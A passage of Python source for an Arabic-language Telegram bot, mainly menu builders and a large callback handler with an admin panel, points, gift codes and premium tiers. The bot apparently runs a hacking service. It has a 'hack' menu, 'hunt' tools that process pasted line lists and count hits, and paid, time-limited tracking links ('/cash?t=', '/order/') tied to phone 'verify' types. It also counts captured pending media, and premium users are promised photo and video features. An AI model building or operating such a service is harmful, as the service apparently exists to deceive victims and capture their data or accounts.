    return {"inline_keyboard": rows}


def texts_in_group_menu(gi):
    groups = list(TEXT_GROUPS.items())
    if gi < 0 or gi >= len(groups): return texts_groups_menu()
    _, keys = groups[gi]
    rows = [[{"text": TEXT_KEYS.get(k, k), "callback_data": f"adm:edit_text:{k}:{gi}"}]
            for k in keys]
    rows.append([{"text": get_btn("btn_back"), "callback_data": "adm:texts"}])
    return {"inline_keyboard": rows}


def edit_button_menu(key, gi):
    w = get_btn_width(key)
    own = is_owner_only(key)
    return {"inline_keyboard": [
        [{"text": "📝 تعديل الاسم", "callback_data": f"adm:btn_name:{key}:{gi}"}],
        [{"text": "🎨 تغيير اللون", "callback_data": f"adm:btn_style:{key}:{gi}"}],
        [{"text": "⭐ ملصق مميز", "callback_data": f"adm:btn_icon:{key}:{gi}"}],
        [{"text": f"↔️ العرض: {'كامل' if w == 2 else 'نصف (جنب زر)'}",
          "callback_data": f"adm:btn_width:{key}:{gi}"}],
        [{"text": f"👑 للمالك فقط: {'✅' if own else '❌'}",
          "callback_data": f"adm:tgl_owner:{key}:{gi}"}],
        [{"text": "👁 تبديل الظهور", "callback_data": f"adm:tgl:{key}:{gi}"}],
        [{"text": "❌ رجوع", "callback_data": f"adm:bg:{gi}"}],
    ]}


def style_picker_menu(key, gi):
    cur = get_btn_style(key)

    def m(s): return "✅ " if cur == s else ""

    return {"inline_keyboard": [
        [{"text": f"{m('primary')}🔵 أزرق", "callback_data": f"adm:set_style:{key}:{gi}:primary"}],
        [{"text": f"{m('success')}🟢 أخضر", "callback_data": f"adm:set_style:{key}:{gi}:success"}],
        [{"text": f"{m('danger')}🔴 أحمر", "callback_data": f"adm:set_style:{key}:{gi}:danger"}],
        [{"text": f"{m('')}⚪ بدون", "callback_data": f"adm:set_style:{key}:{gi}:none"}],
        [{"text": "↩️ رجوع", "callback_data": f"adm:edit_btn:{key}:{gi}"}],
    ]}


def width_menu(key, gi):
    cur = get_btn_width(key)

    def m(v): return "✅ " if cur == v else ""

    return {"inline_keyboard": [
        [{"text": f"{m(2)}⬛ كامل (صف لوحده)", "callback_data": f"adm:set_w:{key}:{gi}:2"}],
        [{"text": f"{m(1)}⬜ نصف (زرين جنب بعض)", "callback_data": f"adm:set_w:{key}:{gi}:1"}],
        [{"text": "↩️ رجوع", "callback_data": f"adm:edit_btn:{key}:{gi}"}],
    ]}


def move_menus_menu():
    rows = [[{"text": MENU_NAMES[mid], "callback_data": f"adm:mv:{mid}"}]
            for mid in MENU_LAYOUT.keys()]
    rows.append([{"text": get_btn("btn_back"), "callback_data": "admin_panel"}])
    return {"inline_keyboard": rows}


def move_view_menu(menu_id):
    order = get_menu_order(menu_id)
    rows = []
    for i, key in enumerate(order):
        row = []
        row.append({"text": "⬆️", "callback_data": f"adm:mvup:{menu_id}:{i}"} if i > 0
                   else {"text": "—", "callback_data": "noop"})
        row.append({"text": f"{i+1}. {get_btn(key)}", "callback_data": "noop"})
        row.append({"text": "⬇️", "callback_data": f"adm:mvdown:{menu_id}:{i}"}
                   if i < len(order) - 1 else {"text": "—", "callback_data": "noop"})
        rows.append(row)
    rows.append([{"text": "🔄 إعادة الترتيب الأصلي", "callback_data": f"adm:mvreset:{menu_id}"}])
    rows.append([{"text": get_btn("btn_back"), "callback_data": "adm:move"}])
    return {"inline_keyboard": rows}


def move_menu_hint(menu_id):
    return (f"🔀 <b>نقل الأزرار</b>\n\n"
            f"📂 القسم: <b>{MENU_NAMES.get(menu_id, menu_id)}</b>\n\n"
            f"استخدم الأسهم ⬆️ ⬇️ لتحريك أي زر لأعلى أو لأسفل.\n"
            f"سيتم حفظ الترتيب فوراً ✅")


_bot_username_cache = {"val": None}


def get_bot_username():
    if _bot_username_cache["val"]: return _bot_username_cache["val"]
    try:
        r = SESSION.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getMe", timeout=6).json()
        if r.get("ok"):
            _bot_username_cache["val"] = r["result"]["username"]
            return _bot_username_cache["val"]
    except: pass
    return "YourBot"


def can_claim_daily(uid):
    u = db_one("SELECT last_daily FROM users WHERE telegram_id=?", (uid,))
    if not u or not u["last_daily"]: return True, 0
    try:
        last = datetime.strptime(u["last_daily"], "%Y-%m-%d %H:%M:%S")
    except: return True, 0
    el = (datetime.now() - last).total_seconds() / 3600
    if el >= 24: return True, 0
    return False, 24 - el


def format_hours(h):
    hrs = int(h); mins = int((h - hrs) * 60)
    if hrs > 0 and mins > 0: return f"{hrs} ساعة و {mins} دقيقة"
    if hrs > 0: return f"{hrs} ساعة"
    return f"{mins} دقيقة"
    
# ============================================================
#  معالجة الأزرار (الجزء الأول)
# ============================================================

def handle_callback(cq):
    cb = cq.get("data", "")
    cb_id = cq.get("id")
    u = cq["from"]
    cid = u["id"]
    uname = u.get("username", "")
    fname = u.get("first_name", "صديقي")
    mid = (cq.get("message") or {}).get("message_id")

    save_user(cid, uname, fname)

    if cb == "noop": tg_answer(cb_id); return

    if cb.startswith("cap:"):
        try: ans = int(cb.split(":", 1)[1])
        except: tg_answer(cb_id, "❌", True); return
        if verify_captcha_answer(cid, ans):
            tg_answer(cb_id, "✅ تم التحقق")
            try: tg_delete(cid, mid)
            except: pass
            reward = int(get_setting("captcha_reward", "1"))
            add_points(cid, reward)
            pts = get_points(cid)
            tg_send(cid, render_text(get_setting("text_captcha_ok"), reward=reward, points=pts))
            if not is_subscribed(cid):
                send_force_sub(cid)
            else:
                tg_send(cid, render_text(get_setting("welcome_main"),
                                         name=escape(fname), points=pts), main_menu(cid))
        else:
            tg_answer(cb_id, "❌ إجابة خاطئة", True)
            send_captcha(cid, fname)
        return

    if cb == "check_sub":
        if is_subscribed(cid):
            tg_answer(cb_id, "✅ تم")
            try: tg_delete(cid, mid)
            except: pass
            tg_send(cid, render_text(get_setting("welcome_main"),
                                     name=escape(fname), points=get_points(cid)), main_menu(cid))
        else:
            tg_answer(cb_id, "❌ لم تشترك", True)
        return

    if not check_captcha(cid):
        tg_answer(cb_id, "❌ أكمل التحقق", True); return
    if not is_subscribed(cid):
        tg_answer(cb_id, "❌ اشترك أولاً", True); return

    # ============ ✅ البحث المتقدم (زر ظاهر للجميع، لكن للمميزين فقط) ============
    if cb == "lookup:start":
        if not is_premium(cid):
            # زر ظاهر لكن غير قابل للاستخدام لغير المميزين
            tg_answer(cb_id, "⭐ ميزة للمميزين فقط", True)
            kb = {"inline_keyboard": [
                [{"text": "👨‍💻 راسل المطور", "url": SUPPORT_URL}],
                [{"text": get_btn("btn_back"), "callback_data": "menu_home"}]]}
            tg_edit(cid, mid, render_text(get_setting("text_premium_only")), kb)
            return
        set_setting(f"await_lookup_{cid}", "1")
        tg_answer(cb_id, "🔍")
        tg_edit(cid, mid, render_text(get_setting("text_lookup_start")),
                {"inline_keyboard": [
                    [{"text": "❌ إلغاء", "callback_data": "lookup:cancel"}]]})
        return

    if cb == "lookup:cancel":
        set_setting(f"await_lookup_{cid}", "")
        tg_answer(cb_id, "✅ تم الإلغاء")
        try:
            tg_edit(cid, mid, render_text(get_setting("welcome_main"),
                                          name=escape(fname), points=get_points(cid)),
                    main_menu(cid))
        except: pass
        return

    # ============ أدوات الصيد ============
    if cb.startswith("hunt:start:"):
        tool = cb.split(":")[2]
        cfg = HUNT_TOOLS.get(tool)
        if not cfg: tg_answer(cb_id, "❌"); return
        if cfg["premium"] and not is_premium(cid):
            tg_answer(cb_id, "⭐ ميزة للمميزين", True)
            kb = {"inline_keyboard": [
                [{"text": "👨‍💻 راسل المطور", "url": SUPPORT_URL}],
                [{"text": get_btn("btn_back"), "callback_data": "menu_home"}]]}
            tg_edit(cid, mid, render_text(get_setting("text_premium_only")), kb)
            return
        hits, total = hunt_user_stats(cid, tool)
        txt = render_text(get_setting(cfg["text_key"]), hits=hits, total=total,
                          cost=TIKTOK_COST, points=get_points(cid))
        tg_edit(cid, mid, txt, hunt_tool_menu(tool))
        return

    if cb.startswith("hunt:begin:"):
        tool = cb.split(":")[2]
        cfg = HUNT_TOOLS.get(tool)
        if not cfg: tg_answer(cb_id, "❌"); return
        if cfg["premium"] and not is_premium(cid):
            tg_answer(cb_id, "⭐ ميزة للمميزين", True); return
        if tool == "tiktok":
            if get_points(cid) < TIKTOK_COST:
                tg_answer(cb_id, "❌ تحتاج نقطة واحدة على الأقل", True); return
            ask = render_text(get_setting("text_tiktok_ask"),
                              cost=TIKTOK_COST, points=get_points(cid))
        else:
            ask = render_text(get_setting("text_hunt_ask"), max=MAX_HUNT_LINES)
        set_setting(f"hunt_await_{cid}", tool)
        tg_answer(cb_id, "✅")
        tg_send(cid, ask, {"inline_keyboard": [
            [{"text": "❌ إلغاء", "callback_data": "hunt:cancel"}]]})
        return

    if cb == "hunt:cancel":
        set_setting(f"hunt_await_{cid}", "")
        tg_answer(cb_id, "✅ تم الإلغاء")
        try: tg_delete(cid, mid)
        except: pass
        return

    if cb.startswith("hunt:stats:"):
        tool = cb.split(":")[2]
        cfg = HUNT_TOOLS.get(tool)
        if not cfg: return
        hits, total = hunt_user_stats(cid, tool)
        txt = (f"📊 <b>إحصائياتي — {cfg['name']}</b>\n\n"
               f"👤 صيدك: <b>{hits}</b>\n"
               f"🌍 الصيد الكلي: <b>{total}</b>")
        tg_edit(cid, mid, txt, hunt_tool_menu(tool))
        return

    # ============ القوائم ============
    if cb == "menu_home":
        pts = get_points(cid)
        tg_edit(cid, mid, render_text(get_setting("welcome_main"),
                                      name=escape(fname), points=pts), main_menu(cid)); return

    if cb == "menu_hack":
        tg_edit(cid, mid, render_text(get_setting("text_hack")), hack_menu(cid)); return

    if cb == "menu_devices":
        tg_edit(cid, mid, get_cash_text(cid), cash_menu(cid)); return

    if cb == "menu_apps":
        tg_edit(cid, mid, render_text(get_setting("welcome_apps")), social_menu(cid)); return

    if cb == "menu_games":
        tg_edit(cid, mid, render_text(get_setting("welcome_games")), games_menu(cid)); return

    if cb == "menu_orders":  show_orders(cid, mid); return
    if cb == "menu_profile": show_profile(cid, mid); return
    if cb == "menu_invite":  show_invite(cid, mid); return
    if cb == "menu_daily":   show_daily(cid, mid); return
    if cb == "menu_gift":    show_gift(cid, mid); return

    # ============ إلغاء عام ============
    if cb == "adm:cancel":
        if not is_admin(cid) and get_setting(f"await_gift_code_{cid}", "") != "1":
            return
        for k in [f"await_btn_{cid}", f"await_admin_add_{cid}", f"await_chan_add_{cid}",
                  f"await_broadcast_{cid}", f"await_btn_group_{cid}", f"await_btn_icon_{cid}",
                  f"await_btn_icon_group_{cid}", f"await_text_{cid}", f"await_text_group_{cid}",
                  f"await_cap_rew_{cid}", f"await_daily_rew_{cid}", f"await_ref_rew_{cid}",
                  f"await_gift_code_{cid}", f"await_gift_points_{cid}", f"await_prem_add_{cid}",
                  f"await_lookup_{cid}"]:
            set_setting(k, "")
        tg_answer(cb_id, "✅ تم الإلغاء")
        try: tg_delete(cid, mid)
        except: pass
        return

    if cb == "gift:enter":
        set_setting(f"await_gift_code_{cid}", "1")
        tg_send(cid, render_text(get_setting("text_gift_code"), points=get_points(cid)),
                {"inline_keyboard": [[{"text": "❌ إلغاء", "callback_data": "adm:cancel"}]]})
        return

    if cb == "daily:claim":
        can, _ = can_claim_daily(cid)
        if not can:
            tg_answer(cb_id, "⏳ استلمت هديتك اليوم", True); return
        reward = int(get_setting("daily_reward", "1"))
        add_points(cid, reward)
        db_write("UPDATE users SET last_daily=? WHERE telegram_id=?", (now_str(), cid))
        tg_answer(cb_id, f"🎉 +{reward} نقطة")
        tg_send(cid, render_text(get_setting("text_daily_ok"), reward=reward, points=get_points(cid)))
        show_daily(cid, mid)
        return

    # ========== قسم الهاتف ==========
    if cb.startswith("svcreq:"):
        vtype = cb.split(":", 1)[1]
        if vtype == "all": title = "🌐 التحقق الكامل"
        elif vtype in VERIFY_TYPES: title = VERIFY_TYPES[vtype]["label"]
        else: tg_answer(cb_id, "غير معروف", True); return
        if vtype in PREMIUM_TYPES and not is_premium(cid):
            tg_answer(cb_id, "⭐ ميزة للمميزين", True)
            kb = {"inline_keyboard": [
                [{"text": "👨‍💻 راسل المطور", "url": SUPPORT_URL}],
                [{"text": get_btn("btn_back"), "callback_data": "menu_devices"}]]}
            tg_edit(cid, mid, render_text(get_setting("text_premium_only")), kb)
            return
        tg_edit(cid, mid, render_text(get_setting("text_hours_pick"),
                                      service=title, points=get_points(cid)),
                hours_menu(vtype, cid, is_device=True))
        return

    if cb.startswith("dhrs:"):
        parts = cb.split(":")
        service_key, hours = parts[1], int(parts[2])
        pts = get_points(cid)
        if pts < hours:
            txt = render_text(get_setting("text_no_points"), points=pts,
                              required=hours, missing=hours - pts)
            kb = {"inline_keyboard": [
                [{"text": "🎁 الهدية اليومية", "callback_data": "menu_daily"}],
                [{"text": "👥 دعوة أصدقاء", "callback_data": "menu_invite"}],
                [{"text": "🎫 تفعيل كود", "callback_data": "gift:enter"}],
                [{"text": get_btn("btn_back"), "callback_data": "menu_devices"}]]}
            tg_edit(cid, mid, txt, kb); return
        if not spend_points(cid, hours):
            tg_answer(cb_id, "❌ فشل", True); return
        life = hours * 3600
        tk = create_verify_token(cid, uname, fname, service_key, life_seconds=life)
        expires = int(time.time()) + life
        db_write("""INSERT INTO links(token, telegram_id, service_key, created_at, used_count, hours, expires_at)
                    VALUES(?,?,?,?,0,?,?)""",
                 (tk, cid, service_key, now_str(), hours, expires))
        url = f"{BASE_URL}/cash?t={tk}"
        exp_str = datetime.fromtimestamp(expires).strftime("%Y-%m-%d %H:%M")
        txt = render_text(get_setting("text_link_ready"), url=url, hours=hours,
                          expires=exp_str, points=get_points(cid))
        tg_answer(cb_id, "✅ تم")
        tg_edit(cid, mid, txt, {"inline_keyboard": [
            [{"text": "🌐 فتح صفحة التحقق", "url": url}],
            [{"text": get_btn("btn_back"), "callback_data": "menu_home"}]]})
        return

    # ========== التطبيقات والألعاب ==========
    if cb.startswith("svc:"):
        key = cb.split(":", 1)[1]
        if key not in SERVICES:
            tg_answer(cb_id, "❌ خدمة غير معروفة", True); return
        tg_edit(cid, mid, render_text(get_setting("text_hours_pick"),
                                      service=SERVICES[key]["name"], points=get_points(cid)),
                hours_menu(key, cid, is_device=False))
        return

    if cb.startswith("hrs:"):
        parts = cb.split(":")
        service_key, hours = parts[1], int(parts[2])
        pts = get_points(cid)
        if pts < hours:
            txt = render_text(get_setting("text_no_points"), points=pts,
                              required=hours, missing=hours - pts)
            kb = {"inline_keyboard": [
                [{"text": "🎁 الهدية اليومية", "callback_data": "menu_daily"}],
                [{"text": "👥 دعوة أصدقاء", "callback_data": "menu_invite"}],
                [{"text": "🎫 تفعيل كود", "callback_data": "gift:enter"}],
                [{"text": get_btn("btn_back"), "callback_data": "menu_home"}]]}
            tg_edit(cid, mid, txt, kb); return
        if not spend_points(cid, hours):
            tg_answer(cb_id, "❌ فشل", True); return
        token = secrets.token_urlsafe(22)
        expires = int(time.time()) + hours * 3600
        db_write("""INSERT INTO links(token, telegram_id, service_key, created_at, used_count, hours, expires_at)
                    VALUES(?,?,?,?,0,?,?)""",
                 (token, cid, service_key, now_str(), hours, expires))
        url = f"{BASE_URL}/order/{token}"
        exp_str = datetime.fromtimestamp(expires).strftime("%Y-%m-%d %H:%M")
        txt = render_text(get_setting("text_link_ready"), url=url, hours=hours,
                          expires=exp_str, points=get_points(cid))
        tg_answer(cb_id, "✅ تم")
        tg_edit(cid, mid, txt, {"inline_keyboard": [
            [{"text": "🌐 فتح صفحة الطلب", "url": url}],
            [{"text": get_btn("btn_back"), "callback_data": "menu_home"}]]})
        return

    # ========== لوحة الأدمن ==========
    if cb == "admin_panel":
        if not is_admin(cid): tg_answer(cb_id, "🚫", True); return
        tg_edit(cid, mid, "🛠 <b>لوحة التحكم</b>", admin_panel()); return

    if cb == "adm:stats":
        if not is_admin(cid): return
        users = db_one("SELECT COUNT(*) c FROM users")["c"]
        orders = db_one("SELECT COUNT(*) c FROM orders")["c"]
        links = db_one("SELECT COUNT(*) c FROM links")["c"]
        active = db_one("SELECT COUNT(*) c FROM links WHERE expires_at > ? AND cleaned = 0",
                        (int(time.time()),))["c"]
        admins = db_one("SELECT COUNT(*) c FROM admins")["c"] + 1
        premiums = db_one("SELECT COUNT(*) c FROM premium_users")["c"]
        chans = db_one("SELECT COUNT(*) c FROM force_channels")["c"]
        refs = db_one("SELECT COUNT(*) c FROM referrals")["c"]
        gifts = db_one("SELECT COUNT(*) c FROM gift_codes")["c"]
        pending = db_one("SELECT COUNT(*) c FROM pending_media")["c"]
        today = datetime.now().strftime("%Y-%m-%d")
        tu = db_one("SELECT COUNT(*) c FROM users WHERE created_at LIKE ?", (today+"%",))["c"]
        txt = (f"📊 <b>إحصائيات البوت</b>\n\n━━━━━━━━━━━━━━━━\n"
               f"👥 المستخدمين: <b>{users}</b>\n🆕 اليوم: <b>{tu}</b>\n"
               f"📦 الطلبات: <b>{orders}</b>\n🔗 الروابط: <b>{links}</b>\n"
               f"🟢 النشطة: <b>{active}</b>\n👥 الدعوات: <b>{refs}</b>\n"
               f"⭐ المميزين: <b>{premiums}</b>\n🎫 الأكواد: <b>{gifts}</b>\n"
               f"📸 وسائط: <b>{pending}</b>\n👮 المشرفين: <b>{admins}</b>\n"
               f"📢 القنوات: <b>{chans}</b>\n━━━━━━━━━━━━━━━━\n🕒 {now_str()}")
        tg_edit(cid, mid, txt, {"inline_keyboard": [
            [{"text": get_btn("btn_back"), "callback_data": "admin_panel"}]]})
        return

    if cb == "adm:hunt_stats":
        if not is_admin(cid): return
        txt = "🎯 <b>إحصائيات الصيد</b>\n\n━━━━━━━━━━━━━━━━\n"
        for t, cfg in HUNT_TOOLS.items():
            c = db_one("SELECT COUNT(*) c FROM hunt_hits WHERE tool=?", (t,))["c"]
            txt += f"{cfg['emoji']} {cfg['name']}: <b>{c}</b>\n"
        total = db_one("SELECT COUNT(*) c FROM hunt_hits")["c"]
        txt += f"━━━━━━━━━━━━━━━━\n📊 الإجمالي: <b>{total}</b>\n\n"
        top = db_all("""SELECT telegram_id, COUNT(*) c FROM hunt_hits
                        GROUP BY telegram_id ORDER BY c DESC LIMIT 5""")
        if top:
            txt += "🏆 <b>أفضل الصيادين:</b>\n"
            for i, r in enumerate(top, 1):
                ui = db_one("SELECT first_name, username FROM users WHERE telegram_id=?",
                            (r["telegram_id"],))
                nm = ui["first_name"] if ui else "—"
                txt += f"{i}. {escape(nm or '—')} — <b>{r['c']}</b> (<code>{r['telegram_id']}</code>)\n"
        tg_edit(cid, mid, txt, {"inline_keyboard": [
            [{"text": get_btn("btn_back"), "callback_data": "admin_panel"}]]})
        return


    # ========== نقل الأزرار ==========
    if cb == "adm:move":
        if not is_admin(cid): return
        tg_edit(cid, mid, "🔀 <b>نقل الأزرار</b>\n\nاختر القسم:", move_menus_menu()); return

    if cb.startswith("adm:mv:"):
        if not is_admin(cid): return
        menu_id = cb.split(":")[2]
        if menu_id not in MENU_LAYOUT: return
        tg_edit(cid, mid, move_menu_hint(menu_id), move_view_menu(menu_id)); return

    if cb.startswith("adm:mvup:") or cb.startswith("adm:mvdown:"):
        if not is_admin(cid): return
        parts = cb.split(":")
        act, menu_id = parts[1], parts[2]
        try: idx = int(parts[3])
        except: tg_answer(cb_id, "❌"); return
        if menu_id not in MENU_LAYOUT: return
        order = get_menu_order(menu_id)
        j = idx - 1 if act == "mvup" else idx + 1
        if 0 <= idx < len(order) and 0 <= j < len(order):
            order[idx], order[j] = order[j], order[idx]
            save_menu_order(menu_id, order)
            tg_answer(cb_id, "✅ تم النقل")
        else:
            tg_answer(cb_id, "❌ لا يمكن")
        tg_edit(cid, mid, move_menu_hint(menu_id), move_view_menu(menu_id))
        return

    if cb.startswith("adm:mvreset:"):
        if not is_admin(cid): return
        menu_id = cb.split(":")[2]
        if menu_id not in MENU_LAYOUT: return
        set_setting(f"menu_order_{menu_id}", "")
        tg_answer(cb_id, "🔄 تمت الإعادة")
        tg_edit(cid, mid, move_menu_hint(menu_id), move_view_menu(menu_id))
        return

    # ========== عرض الأزرار ==========
    if cb == "adm:width":
        if not is_admin(cid): return
        tg_edit(cid, mid,
                "↔️ <b>عرض الأزرار</b>\n\nاختر القسم ثم الزر الذي تريد تغيير عرضه:",
                move_menus_menu()); return

    # ========== الأعضاء المميزون ==========
    if cb == "adm:premiums":
        if not is_admin(cid): return
        tg_edit(cid, mid, "⭐ <b>الأعضاء المميزون</b>\n\nيمكنهم استخدام أدوات الصيد والصورة والفيديو.",
                premiums_menu()); return

    if cb == "adm:add_prem":
        if not is_admin(cid): return
        set_setting(f"await_prem_add_{cid}", "1")
        tg_send(cid, "➕ أرسل ID المستخدم لرفعه عضواً مميزاً:",
                {"inline_keyboard": [[{"text": "❌ إلغاء", "callback_data": "adm:cancel"}]]})
        return

    if cb == "adm:del_prem":
        if not is_admin(cid): return
        rows = get_premium_users()
        if not rows:
            tg_send(cid, "لا يوجد أعضاء مميزون"); return
        kb = {"inline_keyboard": [[{"text": f"🗑 {r['telegram_id']}",
                                     "callback_data": f"adm:rm_prem:{r['telegram_id']}"}] for r in rows]}
        kb["inline_keyboard"].append([{"text": get_btn("btn_back"), "callback_data": "adm:premiums"}])
        tg_edit(cid, mid, "🗑 اختر عضواً لحذفه:", kb); return

    if cb.startswith("adm:rm_prem:"):
        if not is_admin(cid): return
        tid = int(cb.split(":")[2])
        del_premium(tid)
        tg_answer(cb_id, "✅ تم الحذف")
        tg_edit(cid, mid, f"✅ تم حذف <code>{tid}</code>",
                {"inline_keyboard": [[{"text": get_btn("btn_back"), "callback_data": "adm:premiums"}]]})
        return

    if cb == "adm:list_prem":
        if not is_admin(cid): return
        rows = get_premium_users()
        txt = "⭐ <b>الأعضاء المميزون</b>\n\n" + ("لا يوجد" if not rows else "")
        for i, r in enumerate(rows, 1):
            ui = db_one("SELECT first_name, username FROM users WHERE telegram_id=?",
                        (r["telegram_id"],))
            nm = ui["first_name"] if ui else "—"
            un = f"@{ui['username']}" if ui and ui["username"] else "—"
            txt += f"{i}. <b>{escape(nm)}</b> ({escape(un)})\n   🆔 <code>{r['telegram_id']}</code>\n\n"
        tg_edit(cid, mid, txt, {"inline_keyboard": [
            [{"text": get_btn("btn_back"), "callback_data": "adm:premiums"}]]})
        return

    # ========== أكواد الهدايا ==========
    if cb == "adm:gifts":
        if not is_admin(cid): return
        tg_edit(cid, mid, "🎫 <b>أكواد الهدايا</b>", gifts_menu()); return

    if cb == "adm:gift_new":
        if not is_admin(cid): return
        set_setting(f"await_gift_points_{cid}", "1")
        tg_send(cid, "💎 أرسل عدد النقاط للكود:",
                {"inline_keyboard": [[{"text": "❌", "callback_data": "adm:cancel"}]]})
        return

    if cb == "adm:gift_stats":
        if not is_admin(cid): return
        total = db_one("SELECT COUNT(*) c FROM gift_codes")["c"]
        used = db_one("SELECT COUNT(*) c FROM gift_codes WHERE used_by != 0")["c"]
        pts = db_one("SELECT COALESCE(SUM(points),0) s FROM gift_codes WHERE used_by != 0")["s"]
        txt = (f"🎫 <b>إحصائيات الأكواد</b>\n\n📊 الإجمالي: <b>{total}</b>\n"
               f"✅ مستخدم: <b>{used}</b>\n🟢 نشط: <b>{total-used}</b>\n"
               f"💎 مجموع النقاط: <b>{pts}</b>")
        tg_edit(cid, mid, txt, {"inline_keyboard": [
            [{"text": get_btn("btn_back"), "callback_data": "adm:gifts"}]]})
        return

    if cb == "adm:gift_list":
        if not is_admin(cid): return
        rows = db_all("SELECT * FROM gift_codes ORDER BY created_at DESC LIMIT 20")
        txt = "📋 <b>آخر 20 كود</b>\n\n"
        for r in rows:
            txt += f"<code>{r['code']}</code>\n💎 {r['points']} | {'✅ مستخدم' if r['used_by'] else '🟢 نشط'}\n\n"
        tg_edit(cid, mid, txt, {"inline_keyboard": [
            [{"text": get_btn("btn_back"), "callback_data": "adm:gifts"}]]})
        return

    if cb == "adm:links":
        if not is_admin(cid): return
        now_ts = int(time.time())
        active = db_one("SELECT COUNT(*) c FROM links WHERE expires_at > ? AND cleaned = 0", (now_ts,))["c"]
        expired = db_one("SELECT COUNT(*) c FROM links WHERE expires_at <= ? AND expires_at > 0", (now_ts,))["c"]
        total = db_one("SELECT COUNT(*) c FROM links")["c"]
        txt = (f"🔗 <b>الروابط</b>\n\n🟢 نشطة: <b>{active}</b>\n"
               f"🔴 منتهية: <b>{expired}</b>\n📊 الإجمالي: <b>{total}</b>")
        tg_edit(cid, mid, txt, {"inline_keyboard": [
            [{"text": get_btn("btn_back"), "callback_data": "admin_panel"}]]})
        return

    if cb == "adm:points":
        if not is_admin(cid): return
        tg_edit(cid, mid, "💎 <b>إعدادات النقاط</b>", points_menu()); return

    for suffix, key in [("set_cap_rew", "captcha_reward"),
                        ("set_daily_rew", "daily_reward"),
                        ("set_ref_rew", "ref_reward")]:
        if cb == f"adm:{suffix}":
            if not is_admin(cid): return
            set_setting(f"await_{suffix.replace('set_','')}_{cid}", "1")
            labels = {"set_cap_rew": "💎 أرسل مكافأة الكابتشا:",
                      "set_daily_rew": "🎁 أرسل مكافأة الهدية:",
                      "set_ref_rew": "👥 أرسل مكافأة الدعوة:"}
            tg_send(cid, labels[suffix],
                    {"inline_keyboard": [[{"text": "❌", "callback_data": "adm:cancel"}]]})
            return

    # ========== المشرفين ==========
    if cb == "adm:admins":
        if not is_admin(cid): return
        tg_edit(cid, mid, "👮 <b>المشرفين</b>", admins_menu()); return

    if cb == "adm:add_admin":
        if not is_admin(cid): return
        set_setting(f"await_admin_add_{cid}", "1")
        tg_send(cid, "➕ أرسل ID:",
                {"inline_keyboard": [[{"text": "❌", "callback_data": "adm:cancel"}]]})
        return

    if cb == "adm:del_admin":
        if not is_admin(cid): return
        rows = db_all("SELECT * FROM admins")
        if not rows: tg_send(cid, "لا يوجد"); return
        kb = {"inline_keyboard": [[{"text": f"🗑 {r['telegram_id']}",
                                     "callback_data": f"adm:rm_admin:{r['telegram_id']}"}] for r in rows]}
        kb["inline_keyboard"].append([{"text": get_btn("btn_back"), "callback_data": "adm:admins"}])
        tg_edit(cid, mid, "🗑 اختر:", kb); return

    if cb.startswith("adm:rm_admin:"):
        if not is_admin(cid): return
        tid = int(cb.split(":")[2])
        db_write("DELETE FROM admins WHERE telegram_id=?", (tid,))
        tg_answer(cb_id, "✅")
        tg_edit(cid, mid, f"✅ تم حذف <code>{tid}</code>",
                {"inline_keyboard": [[{"text": get_btn("btn_back"), "callback_data": "adm:admins"}]]})
        return

    if cb == "adm:list_admin":
        if not is_admin(cid): return
        rows = db_all("SELECT * FROM admins")
        txt = f"👮 <b>المشرفين</b>\n\n👑 المالك: <code>{OWNER_ID}</code>\n\n"
        for i, r in enumerate(rows, 1): txt += f"{i}. <code>{r['telegram_id']}</code>\n"
        tg_edit(cid, mid, txt, {"inline_keyboard": [
            [{"text": get_btn("btn_back"), "callback_data": "adm:admins"}]]})
        return

    # ========== القنوات ==========
    if cb == "adm:channels":
        if not is_admin(cid): return
        st = "✅" if get_setting("force_sub_enabled", "1") == "1" else "❌"
        tg_edit(cid, mid, f"📢 <b>الاشتراك الإجباري</b>\n\nالحالة: <b>{st}</b>",
                channels_menu()); return

    if cb == "adm:add_chan":
        if not is_admin(cid): return
        set_setting(f"await_chan_add_{cid}", "1")
        tg_send(cid, "➕ أرسل: <code>@channel | اسم</code>",
                {"inline_keyboard": [[{"text": "❌", "callback_data": "adm:cancel"}]]})
        return

    if cb == "adm:del_chan":
        if not is_admin(cid): return
        rows = get_channels()
        if not rows: tg_send(cid, "لا توجد"); return
        kb = {"inline_keyboard": [[{"text": f"🗑 {r['title'] or r['chat_id']}",
                                     "callback_data": f"adm:rm_chan:{r['id']}"}] for r in rows]}
        kb["inline_keyboard"].append([{"text": get_btn("btn_back"), "callback_data": "adm:channels"}])
        tg_edit(cid, mid, "🗑 اختر:", kb); return

    if cb.startswith("adm:rm_chan:"):
        if not is_admin(cid): return
        i = cb.split(":")[2]
        db_write("DELETE FROM force_channels WHERE id=?", (i,))
        tg_answer(cb_id, "✅")
        tg_edit(cid, mid, "✅", {"inline_keyboard": [
            [{"text": get_btn("btn_back"), "callback_data": "adm:channels"}]]})
        return

    if cb == "adm:list_chan":
        if not is_admin(cid): return
        rows = get_channels()
        txt = "📋 <b>القنوات</b>\n\n"
        for i, r in enumerate(rows, 1):
            txt += f"{i}. <b>{escape(r['title'])}</b>\n   🆔 <code>{r['chat_id']}</code>\n\n"
        tg_edit(cid, mid, txt, {"inline_keyboard": [
            [{"text": get_btn("btn_back"), "callback_data": "adm:channels"}]]})
        return

    if cb == "adm:toggle_fs":
        if not is_admin(cid): return
        set_setting("force_sub_enabled",
                    "0" if get_setting("force_sub_enabled", "1") == "1" else "1")
        tg_answer(cb_id, "✅")
        handle_callback({**cq, "data": "adm:channels"})
        return

    # ========== الأزرار ==========
    if cb == "adm:buttons":
        if not is_admin(cid): return
        tg_edit(cid, mid, "🎨 <b>تعديل الأزرار</b>", buttons_groups_menu()); return

    if cb.startswith("adm:bg:"):
        if not is_admin(cid): return
        gi = int(cb.split(":")[2])
        tg_edit(cid, mid, f"🎨 <b>{list(BUTTON_GROUPS.keys())[gi]}</b>",
                buttons_in_group_menu(gi)); return

    if cb.startswith("adm:edit_btn:"):
        if not is_admin(cid): return
        parts = cb.split(":")
        key, gi = parts[2], parts[3] if len(parts) > 3 else "0"
        st_names = {"primary": "🔵", "success": "🟢", "danger": "🔴", "": "⚪"}
        tg_edit(cid, mid,
                f"✏️ <b>تعديل الزر</b>\n\n📛 {escape(get_btn(key))}\n"
                f"🎨 {st_names.get(get_btn_style(key), '⚪')}\n"
                f"⭐ {get_btn_icon(key) or 'بدون'}\n"
                f"↔️ العرض: {'كامل' if get_btn_width(key) == 2 else 'نصف'}\n"
                f"👑 للمالك فقط: {'✅' if is_owner_only(key) else '❌'}",
